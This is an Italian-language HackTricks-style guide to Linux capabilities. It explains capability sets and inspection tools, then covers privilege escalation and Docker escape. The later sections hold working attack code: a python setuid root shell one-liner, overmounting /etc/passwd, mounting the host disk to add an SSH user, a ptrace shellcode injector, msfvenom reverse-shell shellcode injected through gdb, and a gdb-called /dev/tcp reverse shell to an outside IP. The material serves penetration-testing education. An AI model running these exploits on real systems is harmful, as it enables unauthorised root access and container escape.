# <span class="translation-source-anchor" id="linux-capabilities"></span>Capability di Linux

{{#include ../../banners/hacktricks-training.md}}

Le capability di Linux suddividono i **privilegi di root in unità più piccole e distinte**, consentendo ai processi di disporre di un sottoinsieme di privilegi. In questo modo si riducono i rischi, evitando di concedere inutilmente tutti i privilegi di root.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Il problema:

- Gli utenti normali dispongono di permessi limitati per operazioni come aprire socket raw o associare porte Internet inferiori a 1024; le capability consentono di concedere solo l'operazione necessaria, anziché tutti i privilegi di root.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Set di capability:

Linux espone questi set di capability per thread e il kernel ne applica i vincoli quando un processo cambia credenziali o esegue un file.<sup>[[14]](#references)</sup>

1. **Ereditabile (CapInh)**:

   - **Scopo**: identifica le capability che possono contribuire al set consentito dopo `execve()` quando il file eseguito presenta capability di file ereditabili corrispondenti.
   - **Funzionamento**: il set ereditabile del thread viene mantenuto attraverso `execve()`; da solo non rende effettive tali capability.
   - **Restrizioni**: l'aggiunta di una capability a questo set è vincolata dai set consentito e limite.<sup>[[14]](#references)</sup>

2. **Effettivo (CapEff)**:

   - **Scopo**: rappresenta le capability effettivamente utilizzate da un processo in un dato momento.
   - **Funzionamento**: è il set di capability che il kernel verifica per concedere l'autorizzazione a varie operazioni. Per i file, questo set può essere un flag che indica se le capability consentite del file debbano essere considerate effettive.
   - **Importanza**: il set effettivo è fondamentale per i controlli immediati dei privilegi, poiché rappresenta il set attivo di capability utilizzabili da un processo.

3. **Consentito (CapPrm)**:

   - **Scopo**: definisce l'insieme massimo di capability di cui un processo può disporre.
   - **Funzionamento**: un processo può trasferire una capability dal set consentito a quello effettivo, ottenendo la possibilità di utilizzarla. Può anche eliminare capability dal proprio set consentito.
   - **Limite**: se una capability viene eliminata da questo set, normalmente non può essere ripristinata senza eseguire un file che la concede o senza un'altra transizione privilegiata.<sup>[[14]](#references)</sup>

4. **Limite massimo (CapBnd)**:

   - **Scopo**: limita le capability che un processo può acquisire da un file durante `execve()` e quelle che può aggiungere al proprio set ereditabile.
   - **Funzionamento**: il set viene ereditato attraverso `fork()` e mantenuto attraverso `execve()`; le capability possono esserne eliminate se il chiamante dispone di `CAP_SETPCAP`.
   - **Caso d'uso**: rimuovere da questo set le capability non necessarie limita la possibilità di acquisire privilegi in seguito.<sup>[[14]](#references)</sup>

5. **Ambientale (CapAmb)**:
   - **Scopo**: consente a determinate capability di rimanere consentite ed effettive attraverso `execve()` di un programma non privilegiato.
   - **Funzionalità**: le capability ambient vengono aggiunte ai nuovi insiemi permitted ed effective quando il file eseguito non è privilegiato.
   - **Restrizioni**: una capability può essere ambient solo se è presente sia nell’insieme permitted sia in quello inheritable; l’esecuzione di un file set-user-ID/set-group-ID o di un file con capability azzera l’insieme ambient.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Processi e binari: capability

### <span class="translation-source-anchor" id="processes-capabilities"></span>Capability dei processi

Per visualizzare le capability di un processo specifico, usa il file **status** nella directory /proc. Poiché fornisce più dettagli, limitiamoci alle informazioni relative alle capability di Linux.\
Nota che, per tutti i processi in esecuzione, le informazioni sulle capability sono mantenute per thread, mentre le capability dei file sono memorizzate negli attributi estesi `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Puoi trovare le capability definite in /usr/include/linux/capability.h

Puoi trovare le capability del processo corrente con `cat /proc/self/status` o con `capsh --print`, e quelle di altri processi in `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Questo comando dovrebbe restituire cinque righe di capability sulla maggior parte dei sistemi.<sup>[[15]](#references)</sup>

- CapInh = capability ereditate
- CapPrm = capability consentite
- CapEff = capability effettive
- CapBnd = insieme di limitazione
- CapAmb = insieme di capability ambient

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Questi numeri esadecimali non sono molto significativi. Con l’utility `capsh` possiamo convertirli nei nomi delle capability.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Controlliamo ora le **capability** usate da `ping`:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Anche se funziona, c’è un altro metodo più semplice. Per visualizzare le capability di un processo in esecuzione, usa lo strumento **getpcaps** seguito dal suo ID di processo (PID); accetta anche un elenco di ID di processo.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Controlliamo le capability di `tcpdump` dopo aver assegnato al binario `cap_net_admin` e `cap_net_raw` per intercettare il traffico di rete (`tcpdump` è in esecuzione nel processo 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Come puoi vedere, le capability corrispondono ai risultati ottenuti con i due metodi per esaminare un processo. Lo strumento `getpcaps` usa libcap per interrogare le capability di un processo di destinazione e stamparle in formato testuale; accetta uno o più PID.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Capability dei binari

I binari possono avere capability di file applicate durante l’esecuzione. Ad esempio, un binario `ping` può includere la capability `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Puoi **cercare i binari con capability** usando `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Rimuovere capability con capsh

Se rimuoviamo `CAP_NET_RAW` dall’insieme di bounding attualmente in vigore, un programma che necessita di questa capability non dovrebbe più poterla usare.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Oltre all’output dello stesso comando _capsh_ , anche il comando _tcpdump_ dovrebbe generare un errore.

> /bin/bash: /usr/sbin/tcpdump: Operazione non consentita

L’errore indica che `tcpdump` non può essere eseguito con la capability del file richiesta dopo che `CAP_NET_RAW` è stata rimossa dall’insieme di bounding.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Rimuovere le capability

Puoi rimuovere le capability di un file con `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Capability degli utenti

Linux non assegna direttamente le capability dei file a un utente che effettua l’accesso, ma il modulo PAM `pam_cap` può impostare capability ereditabili per le sessioni autenticate usando `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Ogni voce associa nomi o numeri di capability separati da virgole a uno o più nomi utente.<sup>[[17]](#references)</sup>
Esempio di file:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Capability dell’ambiente

Compilando il programma seguente è possibile **avviare una shell bash in un ambiente che fornisce capability**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

All’interno della **shell bash eseguita dal binario ambientale compilato**, è possibile osservare le **nuove capability** (un utente normale non avrà alcuna capability nella sezione «current»).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Puoi **aggiungere solo capability presenti** sia negli insiemi consentiti sia in quelli ereditabili.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Binari consapevoli delle capability / binari inconsapevoli delle capability

Un binario inconsapevole delle capability è un programma con capability di file che non usa libcap per gestirle. Se è impostato il bit effective del file, il kernel abilita le capability consentite del file nell’insieme effective del processo; l’esecuzione può fallire se il processo non ha ottenuto tutte le capability consentite.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Capability dei servizi

Un servizio di sistema eseguito come root può mantenere capability estese, a meno che il suo ambiente di esecuzione non le limiti. In un’unità systemd, `User=` seleziona l’utente del servizio e `AmbientCapabilities=` aggiunge le capability specificate all’insieme ambientale del processo eseguito.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Capability nei container Docker

Docker avvia i container con un insieme predefinito di capability, modificabile con `--cap-add` e `--cap-drop`; un container di esempio può essere esaminato con `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Escalation dei privilegi / evasione dal container

Le capability sono utili quando **vuoi limitare i tuoi processi dopo aver eseguito operazioni con privilegi elevati** (ad esempio, dopo aver configurato chroot e aver associato un socket). Tuttavia, possono essere sfruttate passandogli comandi o argomenti malevoli, che vengono poi eseguiti come root.<sup>[[2]](#references)</sup>

Puoi forzare l’impostazione delle capability dei file sui programmi con `setcap` e interrogarle con `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Per il testo delle capability dei file, `+ep` aggiunge la capability indicata agli insiemi effettivo e consentito; `-` rimuove i flag selezionati.<sup>[[21]](#references)</sup>

Per individuare i programmi con capability in un sistema o in una cartella, usa `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Esempio di exploit

Nel seguente esempio, il binario `/usr/bin/python2.6` risulta vulnerabile all'escalation dei privilegi:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Capability** necessarie a `tcpdump` per **consentire a qualsiasi utente di acquisire pacchetti**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Il caso particolare in cui il nome della capability è omesso

Nel formato testuale di libcap, se `getcap myelf` restituisce `myelf =ep`, significa che **tutte le capability** sono contrassegnate come effettive e consentite, fatto salvo l'insieme di limitazione del processo in esecuzione, il suo spazio dei nomi utente e le altre restrizioni di esecuzione. L'insieme vuoto di capability del file è `myelf =` (senza `e` né `p`); è diverso da un file privo dell'attributo delle capability. Un file `=ep` non modifica di per sé l'UID del processo impostandolo a root, ma un programma in grado di usare `CAP_DAC_READ_SEARCH` o `CAP_DAC_OVERRIDE` può leggere file che altrimenti sarebbero inaccessibili con il suo UID Unix. Prima di considerare le opzioni di input del programma come un percorso privilegiato per leggere file, verifica i permessi del file eseguibile effettivo, lo spazio dei nomi e le capability effettive. Vedi il [formato testuale delle capability](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) e il [comportamento dei valori vuoti](https://man7.org/linux/man-pages/man8/getcap.8.html) di libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** è una capability Linux molto potente, spesso equiparata a un livello quasi equivalente a root per via degli ampi **privilegi amministrativi**, come montare dispositivi o manipolare funzionalità del kernel. Sebbene sia indispensabile per i container che simulano sistemi interi, **`CAP_SYS_ADMIN` comporta notevoli problemi di sicurezza**, soprattutto negli ambienti containerizzati, a causa del potenziale di escalation dei privilegi e compromissione del sistema. Pertanto, il suo utilizzo richiede rigorose valutazioni di sicurezza e una gestione prudente, con una netta preferenza per la rimozione di questa capability dai container dedicati a specifiche applicazioni, così da rispettare il **principio del privilegio minimo** e ridurre la superficie di attacco.<sup>[[14]](#references)</sup>

Per i cambi di spazio dei nomi, l'ambito è importante: `setns()` verifica `CAP_SYS_ADMIN` rispetto allo spazio dei nomi utente proprietario di quello di destinazione. Per entrare in uno spazio dei nomi di mount è necessaria anche `CAP_SYS_CHROOT` nello spazio dei nomi utente del processo chiamante. Una capability detenuta solo all'interno di uno spazio dei nomi utente privato rimappato non consente quindi di entrare arbitrariamente negli spazi dei nomi host iniziali.<sup>[[14]](#references)</sup>

**Esempio con un binario**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Usando Python, puoi montare un file _passwd_ modificato sopra il file _passwd_ reale:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Infine, **monta** il file `passwd` modificato su `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

E potrai **usare `su` come root** con la password "password".

**Esempio con l'ambiente (evasione da Docker)**

Puoi verificare le capability abilitate all'interno del container Docker usando:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Nel risultato precedente puoi vedere che la capability SYS_ADMIN è abilitata.<sup>[[14]](#references)</sup>

- **Montare**

Con l'accesso appropriato ai dispositivi e ai namespace, questo può consentire a un container Docker di **montare un disco host e accedere ai suoi contenuti**. Il nodo del dispositivo deve rappresentare un dispositivo host reale, il cgroup dei dispositivi deve consentirne l'accesso e per montare un filesystem basato su blocchi è necessario `CAP_SYS_ADMIN` nel namespace utente iniziale.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Accesso completo**

Con il metodo precedente siamo riusciti ad accedere a un disco host.\
Se sull'host è in esecuzione un server **ssh** , potresti **creare un utente all'interno del disco montato** e accedervi tramite SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Le letture e scritture dirette in `/mnt/host` costituiscono già un accesso al filesystem dell'host. Il `chroot` finale è solo una comodità per i percorsi e richiede inoltre `CAP_SYS_CHROOT`; non è il passaggio che consente l'evasione.

## CAP_SYS_PTRACE

Con `CAP_SYS_PTRACE`, un processo può tracciare e ispezionare altri processi visibili nel suo namespace PID. Per puntare ai processi host da un container Docker, condividi il namespace PID dell'host con `--pid=host` (oppure unisciti a un namespace che contiene il processo di destinazione).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** concede la possibilità di usare le funzionalità di debug e tracciamento delle chiamate di sistema fornite da `ptrace(2)` e da chiamate di accesso alla memoria di altri processi come `process_vm_readv(2)` e `process_vm_writev(2)`. Sebbene sia potente per la diagnostica e il monitoraggio, se `CAP_SYS_PTRACE` è abilitata senza misure restrittive, come un filtro seccomp su `ptrace(2)`, può compromettere significativamente la sicurezza del sistema. In particolare, può essere sfruttata per aggirare altre restrizioni di sicurezza, soprattutto quelle imposte da seccomp, come dimostrano [prove di concetto (PoC) come questa](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Esempio con un binario (Python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Esempio con un binario (gdb)**

`gdb` con la capability `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

La presenza di una capability su un debugger è solo un indizio da approfondire durante la verifica. Controlla se il processo corrente può eseguire quel file specifico (incluse le autorizzazioni di gruppo e ACL) e se `CAP_SYS_PTRACE` è effettiva dopo l'esecuzione, e se un processo di destinazione con privilegi superiori è visibile e accessibile con ptrace nello stesso namespace PID. `no_new_privs`, un mount `nosuid`, il set di capability vincolanti, Yama, seccomp o un LSM possono cambiare il risultato. Consulta [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) e la [documentazione del kernel su Yama](https://docs.kernel.org/admin-guide/LSM/Yama.html). Elenca i metadati di file e processi senza collegarti a un processo di destinazione.

Crea con msfvenom uno shellcode da iniettare in memoria tramite gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Esegui il debug di un processo root con gdb e copia e incolla le righe gdb generate in precedenza:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Esempio con ambiente (evasione da Docker) - Un altro abuso di gdb**

Se **GDB** è installato (oppure puoi installarlo, ad esempio, con `apk add gdb` o `apt install gdb`), puoi **eseguire il debug di un processo host visibile** e fargli chiamare la funzione `system`. È necessario che `CAP_SYS_PTRACE` sia effettiva nel namespace utente del processo di destinazione e che i processi host siano visibili; **non** è necessario `CAP_SYS_ADMIN`. Yama, lo stato non scaricabile, seccomp e le policy LSM possono comunque impedire il collegamento.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Non potrai vedere l’output del comando eseguito, ma il processo lo eseguirà (quindi ottieni una shell inversa).

> [!WARNING]
> Se ricevi l’errore "No symbol "system" in current context.", consulta l’esempio precedente sul caricamento di uno shellcode in un programma tramite gdb.

**Esempio con ambiente (evasione da Docker) - Iniezione di shellcode**

Puoi verificare le funzionalità abilitate all’interno del container Docker usando:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Elenca i **processi** in esecuzione nell’**host** `ps -eaf`

1. Ottieni l’**architettura** `uname -m`
